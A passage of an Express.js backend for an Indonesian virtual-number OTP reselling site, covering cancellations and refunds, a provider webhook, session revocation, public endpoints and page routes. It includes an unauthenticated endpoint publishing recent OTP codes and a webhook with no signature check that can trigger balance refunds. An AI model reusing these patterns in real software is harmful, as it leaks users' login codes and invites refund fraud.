            // 🔥 LOGIKA CERDAS: Jika provider bilang order SUDAH BATAL, maka kita sinkronkan database dan REFUND otomatis!
            if (errMsg.toLowerCase().includes('canceled') || errCode === 'NOT_FOUND') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['canceled', 'completed'] } }, 
                    { $set: { status: 'canceled' } }, 
                    { new: true } 
                );
                if (updatedTrx) {
                    const user = await User.findById(req.user._id);
                    user.balance += trx.amount; 
                    await user.save();
                }
                return res.json({ success: true, message: 'Disinkronkan: Order telah batal di pusat.' });
            }

            if (errCode === 'CANCEL_TOO_EARLY') {
                return res.status(400).json({ success: false, message: 'Tunggu 2 menit sebelum membatalkan.' });
            }

            return res.status(400).json({ success: false, message: errMsg || 'Gagal membatalkan di provider' });
        }
    } catch (err) {
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem internal' });
    }
});


// =========================================================
// 6. WEBHOOK LISTENER (REALTIME OTP MASUK)
// =========================================================
app.post('/api/webhook/smscode', async (req, res) => {
    try {
        const { event, data } = req.body;
        if (!event || !data) return res.sendStatus(400);

        const trx = await Transaction.findOne({ rumahOtpId: String(data.order_id), provider: 'smscode' });
        if (!trx) return res.sendStatus(200);

        if (event === 'order.otp_received' || event === 'order.completed') {
            if (trx.status !== 'completed') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                    { $set: { status: 'completed', otp_code: data.otp_code } },
                    { new: true }
                );

                if (updatedTrx) {
                    if (updatedTrx.fee > 0) { await distributeFeeToSubAdmin(updatedTrx.fee); }
                    const user = await User.findById(trx.userId);
                    
                    // 🔥 MENGGUNAKAN NOTIFIKASI V2 DI WEBHOOK
                    sendTelegramNotifSmsCode('otp', {
                        trxId: trx.trxId, 
                        username: user.username, 
                        serviceName: trx.serviceName,
                        phoneNumber: trx.phoneNumber, 
                        otpCode: data.otp_code, 
                        price: trx.amount, 
                        fullSms: data.otp_message // <-- Mengambil langsung dari payload Webhook
                    });
                }
            }
        } 
        else if (event === 'order.expired' || event === 'order.canceled') {
            const updatedTrx = await Transaction.findOneAndUpdate(
                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                { $set: { status: 'canceled' } },
                { new: true }
            );
            if (updatedTrx) { await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } }); }
        }

        res.sendStatus(200);
    } catch (error) { res.sendStatus(500); }
});

// ==========================================
// ENDPOINT: PENGATURAN UI WEB (LOGO & FAVICON)
// ==========================================
// 1. Ambil data pengaturan UI
app.get('/api/admin/ui-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const settings = await getAppSettings();
        res.json({ 
            success: true, 
            data: { 
                main_logo: settings.main_logo, 
                favicon: settings.favicon 
            } 
        });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 2. Simpan pengaturan UI
app.post('/api/admin/ui-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { main_logo, favicon } = req.body;
        const settings = await getAppSettings();
        
        if (main_logo) settings.main_logo = main_logo;
        if (favicon) settings.favicon = favicon;
        
        await settings.save();
        res.json({ success: true, message: 'Pengaturan tampilan berhasil disimpan!' });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// ENDPOINT: DETAIL SINGLE TRANSAKSI & REDIRECT PAGE
// ==========================================

// 1. API Endpoint: Mengambil data JSON 1 spesifik transaksi
app.get('/api/transactions/detail/:trxId', protect, async (req, res) => {
    try {
        await connectDB();
        const trx = await Transaction.findOne({ trxId: req.params.trxId, userId: req.user._id });
        
        if (!trx) {
            return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan atau bukan milik Anda.' });
        }
        res.json({ success: true, data: trx });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memuat detail transaksi server.' });
    }
});

// ==========================================================
// 🆕 ENDPOINT: DAFTAR ORDER OTP AKTIF (SERVER-SIDE PERSISTENT LIST)
// Menggantikan localStorage 'active_otp_multi' di orderotp2.html
// Order dianggap "aktif" selama statusnya waiting/pending DAN
// belum ditandai 'done' oleh user (hideFromList = true)
// ==========================================================

// Tambahkan field hideFromList ke schema Transaction (letakkan dekat schema asli, atau gunakan updateOne langsung karena Mongoose fleksibel terhadap field baru walau tidak dideklarasikan eksplisit — namun agar aman & terquery, deklarasikan di schema):
// -> Cukup tambahkan baris ini di dalam transactionSchema yang sudah ada:
//    hideFromList: { type: Boolean, default: false }
// (Lihat instruksi penempatan di bagian bawah jawaban ini)

// 1. Ambil semua order OTP aktif milik user (server 2 / smscode) yang belum di-"Done"-kan
app.get('/api/smscode/active-orders', protect, async (req, res) => {
    try {
        await connectDB();

        // Auto-sweep dulu biar status yang sudah lewat waktu otomatis ke-refresh
        autoSweepPending(req.user._id).catch(() => {});

        const orders = await Transaction.find({
            userId: req.user._id,
            provider: 'smscode',
            type: 'order_otp',
            hideFromList: { $ne: true }
        }).sort({ createdAt: -1 });

        const data = orders.map(trx => ({
            trxId: trx.trxId,
            serviceName: trx.serviceName,
            phoneNumber: trx.phoneNumber,
            amount: trx.amount,
            status: trx.status, // waiting | completed | canceled
            otp_code: trx.otp_code,
            appLogo: trx.appLogo || '',
            createdAt: trx.createdAt
        }));

        res.json({ success: true, data });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memuat daftar order aktif' });
    }
});

// 2. Tandai 1 order sebagai "selesai dilihat" (Done) -> hilang dari list riwayat aktif
//    Hanya boleh dilakukan jika status sudah completed atau canceled (bukan waiting)
app.post('/api/smscode/mark-done', protect, async (req, res) => {
    try {
        await connectDB();
        const { trxId } = req.body;
        if (!trxId) return res.status(400).json({ success: false, message: 'trxId wajib diisi' });

        const trx = await Transaction.findOne({ trxId, userId: req.user._id, provider: 'smscode' });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        if (trx.status === 'waiting') {
            return res.status(400).json({ success: false, message: 'Order masih aktif, tidak bisa disembunyikan.' });
        }

        trx.hideFromList = true;
        await trx.save();

        res.json({ success: true, message: 'Order disembunyikan dari daftar aktif.' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memproses permintaan.' });
    }
});

// ==========================================
// ENDPOINT: MANAJEMEN SESI (DEVICES)
// ==========================================

// Ambil daftar perangkat yang sedang login
app.get('/api/user/sessions', protect, async (req, res) => {
    try {
        const token = req.headers.authorization.split(' ')[1];
        const decoded = jwt.verify(token, process.env.JWT_SECRET);

        const sessions = await Session.find({ userId: req.user._id }).sort({ lastActive: -1 });

        const data = sessions.map(s => ({
            id: s.sessionId,
            deviceName: s.deviceName,
            userAgent: s.userAgent,
            ip: s.ipAddress,
            lastActive: s.lastActive,
            isCurrent: s.sessionId === decoded.sessionId
        }));

        res.json({ success: true, data });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal memuat riwayat perangkat.' });
    }
});

// Hapus (Revoke) sesi perangkat tertentu atau semua perangkat lain
app.post('/api/user/sessions/revoke', protect, async (req, res) => {
    try {
        const { sessionId, revokeAllOthers } = req.body;
        const token = req.headers.authorization.split(' ')[1];
        const decoded = jwt.verify(token, process.env.JWT_SECRET);

        // Jika user memilih "Keluarkan Semua Perangkat Lain"
        if (revokeAllOthers) {
            await Session.deleteMany({ 
                userId: req.user._id, 
                sessionId: { $ne: decoded.sessionId } 
            });
            return res.json({ success: true, message: 'Semua perangkat lain telah dikeluarkan.' });
        }

        // Jika user menghapus 1 perangkat spesifik
        if (sessionId) {
            if (sessionId === decoded.sessionId) {
                return res.status(400).json({ success: false, message: 'Tidak bisa menghapus sesi yang sedang digunakan.' });
            }
            await Session.findOneAndDelete({ userId: req.user._id, sessionId });
            return res.json({ success: true, message: 'Akses perangkat berhasil dicabut.' });
        }

        res.status(400).json({ success: false, message: 'Parameter tidak lengkap.' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mencabut akses perangkat.' });
    }
});

// ==========================================
// ENDPOINT PUBLIC: RIWAYAT OTP SUKSES (LIVE DATA UNTUK INDEX.HTML)
// ==========================================
app.get('/api/public/successful-otps', async (req, res) => {
    try {
        // Hapus fungsi protect agar bisa diakses tanpa login
        await connectDB();
        
        // Ambil data transaksi OTP yang sukses
        const otps = await Transaction.find({
            status: { $in: ['success', 'completed'] }, 
            type: { $in: ['order_otp', 'order_otp_jasaotp'] } 
        })
        .select('phoneNumber otp_code serviceName createdAt -_id') 
        .sort({ createdAt: -1 }) // 🔥 UBAH KE -1 (TERBARU) AGAR LIVE!
        .limit(20); // Ambil 20 data terbaru saja agar web sangat ringan

        // Sensor nomor HP demi privasi keamanan publik
        const safeData = otps.map(trx => {
            let maskedPhone = trx.phoneNumber || "-";
            if (maskedPhone.length >= 10) {
                const firstPart = maskedPhone.slice(0, 4); // Misal: 6285
                const lastPart = maskedPhone.slice(-3);    // Misal: 123
                maskedPhone = firstPart + "****" + lastPart; // Hasil: 6285****123
            }

            return {
                phone: maskedPhone,
                otp: trx.otp_code,
                service: trx.serviceName || 'Layanan'
            };
        });

        res.json({ success: true, count: safeData.length, data: safeData });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengambil data.' });
    }
});

// ==========================================
// ENDPOINT PUBLIC: LAYANAN POPULER SERVER 2 (SMSCODE) UNTUK INDEX.HTML
// ==========================================
app.get('/api/public/popular-services', async (req, res) => {
    try {
        await connectDB();

        // 1. Ambil Settingan Markup dari Database untuk Harga Final
        const appSet = await getAppSettings();
        const persen = appSet.otp_markup_percent || 0;

        // 2. Daftar Layanan Populer yang diincar
        const popularTargets = ['whatsapp', 'facebook', 'twitter', 'x', 'instagram', 'threads', 'dana', 'gopay', 'shopee', 'ovo', 'capcut', 'akulaku', 'telegram'];

        // 3. Tarik data dari SMSCode (Gunakan Country ID 7 = Indonesia sebagai sampel harga dasar yang valid/termurah)
        const response = await axios.get('https://api.smscode.gg/v1/catalog/products?country_id=7', {
            headers: {
                'Authorization': `Bearer ${process.env.SMSCODE_API_TOKEN}`,
                'Content-Type': 'application/json'
            }
        });

        if (!response.data.success || !response.data.data) {
            return res.status(500).json({ success: false, message: 'Gagal mengambil data dari provider' });
        }

        const allProducts = response.data.data;
        const groupedServices = {};

        // 4. Filter & Cari Harga untuk setiap layanan populer
        allProducts.forEach(product => {
            const nameLower = product.name.toLowerCase();

            // Cek apakah produk ini termasuk dalam daftar populer
            const isPopular = popularTargets.some(target => nameLower.includes(target));

            if (isPopular) {
                // Bersihkan penamaan agar rapi di frontend
                let cleanName = product.name.replace(/indonesia|vietnam|malaysia|usa/gi, '').trim();

                // Pengelompokan & Penamaan Rapih
                if (nameLower.includes('whatsapp')) cleanName = 'WhatsApp';
                else if (nameLower.includes('telegram')) cleanName = 'Telegram';
                else if (nameLower.includes('instagram') || nameLower.includes('threads')) cleanName = 'Instagram';
                else if (nameLower.includes('facebook')) cleanName = 'Facebook';
                else if (nameLower.includes('twitter') || nameLower.includes(' x ')) cleanName = 'X / Twitter';
                else if (nameLower.includes('dana')) cleanName = 'DANA';
                else if (nameLower.includes('gopay')) cleanName = 'GoPay';
                else if (nameLower.includes('shopee')) cleanName = 'Shopee';
                else if (nameLower.includes('ovo')) cleanName = 'OVO';
                else if (nameLower.includes('capcut')) cleanName = 'CapCut';
                else if (nameLower.includes('akulaku')) cleanName = 'Akulaku';

                // Hitung Harga Final (Modal + Persentase Markup)
                const modal = parseFloat(product.price);
                const finalPrice = Math.ceil(modal + (modal * (persen / 100)));

                // Simpan yang harganya paling murah sebagai sampel ke Publik
                if (!groupedServices[cleanName] || finalPrice < groupedServices[cleanName].price) {
                    groupedServices[cleanName] = {
                        name: cleanName,
                        price: finalPrice,
                        price_format: `Rp ${finalPrice.toLocaleString('id-ID')}`
                    };
                }
            }
        });

        // 5. Format hasil akhir beserta pembuatan Logo Dinamis
        const finalData = Object.values(groupedServices).map(service => {
            let logoUrl = '';
            const n = service.name.toLowerCase();
            
            // Hardcode logo untuk aplikasi super populer agar lebih elegan
            if (n.includes('whatsapp')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/5/5e/WhatsApp_icon.png';
            else if (n.includes('telegram')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg';
            else if (n.includes('instagram')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg';
            else if (n.includes('facebook')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/0/05/Facebook_Logo_%282019%29.png';
            else if (n.includes('x / twitter')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/c/ce/X_logo_2023.svg';
            else if (n.includes('shopee')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/f/fe/Shopee.svg';
            else if (n.includes('dana')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/7/72/Logo_dana_blue.svg';
            else if (n.includes('gopay')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/8/86/Gopay_logo.svg';
            else if (n.includes('ovo')) logoUrl = 'https://upload.wikimedia.org/wikipedia/commons/e/e1/OVO_logo.svg';
            else {
                // 🔥 LOGIKA LOGO INISIAL 2 HURUF (Misal: Akulaku -> AK)
                // Menggunakan API UI-Avatars, dengan warna background gelap (12161f) dan teks biru (3b82f6)
                const letters = service.name.replace(/[^a-zA-Z]/g, '').substring(0, 2).toUpperCase();
                logoUrl = `https://ui-avatars.com/api/?name=${letters}&background=12161f&color=3b82f6&rounded=true&bold=true&font-size=0.4`;
            }

            return {
                name: service.name,
                price: service.price,
                price_format: service.price_format,
                logo: logoUrl
            };
        });

        // Urutkan berdasarkan harga termurah
        finalData.sort((a, b) => a.price - b.price);

        res.json({ success: true, count: finalData.length, data: finalData });

    } catch (err) {
        console.error(err);
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem' });
    }
});





//===================\\

app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')));
app.get('/daftarharga', (req, res) => res.sendFile(path.join(__dirname, 'public', 'daftarharga.html')));
app.get('/dashboard', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));
app.get('/deposit', (req, res) => res.sendFile(path.join(__dirname, 'public', 'deposit.html')));
app.get('/faq', (req, res) => res.sendFile(path.join(__dirname, 'public', 'faq.html')));
app.get('/forgotpassword', (req, res) => res.sendFile(path.join(__dirname, 'public', 'forgotpassword.html')));
app.get('/informasi', (req, res) => res.sendFile(path.join(__dirname, 'public', 'informasi.html')));
app.get('/login', (req, res) => res.sendFile(path.join(__dirname, 'public', 'login.html')));
app.get('/orderotp', (req, res) => res.sendFile(path.join(__dirname, 'public', 'orderotp.html')));
app.get('/orderotp2', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'orderotp2.html'));
});
app.get('/mutasi', (req, res) => res.sendFile(path.join(__dirname, 'public', 'mutasi.html')));
app.get('/profile', (req, res) => res.sendFile(path.join(__dirname, 'public', 'profile.html')));
app.get('/referral', (req, res) => res.sendFile(path.join(__dirname, 'public', 'referral.html')));
app.get('/register', (req, res) => res.sendFile(path.join(__dirname, 'public', 'register.html')));
app.get('/riwayat', (req, res) => res.sendFile(path.join(__dirname, 'public', 'riwayat.html')));
app.get('/support', (req, res) => res.sendFile(path.join(__dirname, 'public', 'support.html')));
app.get('/loginkedua', (req, res) => res.sendFile(path.join(__dirname, 'public', 'loginkedua.html')));
app.get('/adminkedua', (req, res) => res.sendFile(path.join(__dirname, 'public', 'adminkedua.html')));
app.get('/live', (req, res) => res.sendFile(path.join(__dirname, 'public', 'live.html')));
// Route untuk halaman Temp Mail
app.get('/tempmail', (req, res) => res.sendFile(path.join(__dirname, 'public', 'tempmail.html')));
app.get('/transfer', (req, res) => res.sendFile(path.join(__dirname, 'public', 'transfer.html')));
app.get('/documentaci2', (req, res) => res.sendFile(path.join(__dirname, 'public', 'documentaci2.html')));
// 2. Page Route: Me-render file HTML halaman detail riwayat
app.get('/riwayat/:trxId', (req, res) => {
    // Akan me-render file bernama riwayat_detail.html yang ada di folder public
    res.sendFile(path.join(__dirname, 'public', 'riwayat_detail.html'));
});
app.get('/register/ketentuan_privasi_dan_layanan', (req, res) => res.sendFile(path.join(__dirname, 'public', 'ketentuan_privasi_dan_layanan.html')));
app.get('/daftarharga2', (req, res) => res.sendFile(path.join(__dirname, 'public', 'daftarharga2.html')));

//===================\\

app.get('/admin/login', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'login.html')));
app.get('/admin/users', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'users.html')));
app.get('/admin/adminnotif', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'adminnotif.html')));
app.get('/admin/laporan', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'laporan.html')));
app.get('/admin/ppob', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'ppob.html')));
app.get('/admin/utama', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'index.html')));
app.get('/documentaci', (req, res) => res.sendFile(path.join(__dirname, 'public', 'documentaci.html')));
app.get('/admin/activities', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'activities.html')));
app.get('/admin/controlfee', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'controlfee.html')));
// Route Frontend Settings
app.get('/admin/settings', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin', 'settings.html')));


//====================\\

app.get('/api/settings', (req, res) => { res.json({ success: true, data: settings.web }); });

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`🚀 Server menyala di port ${PORT}`));
module.exports = app;
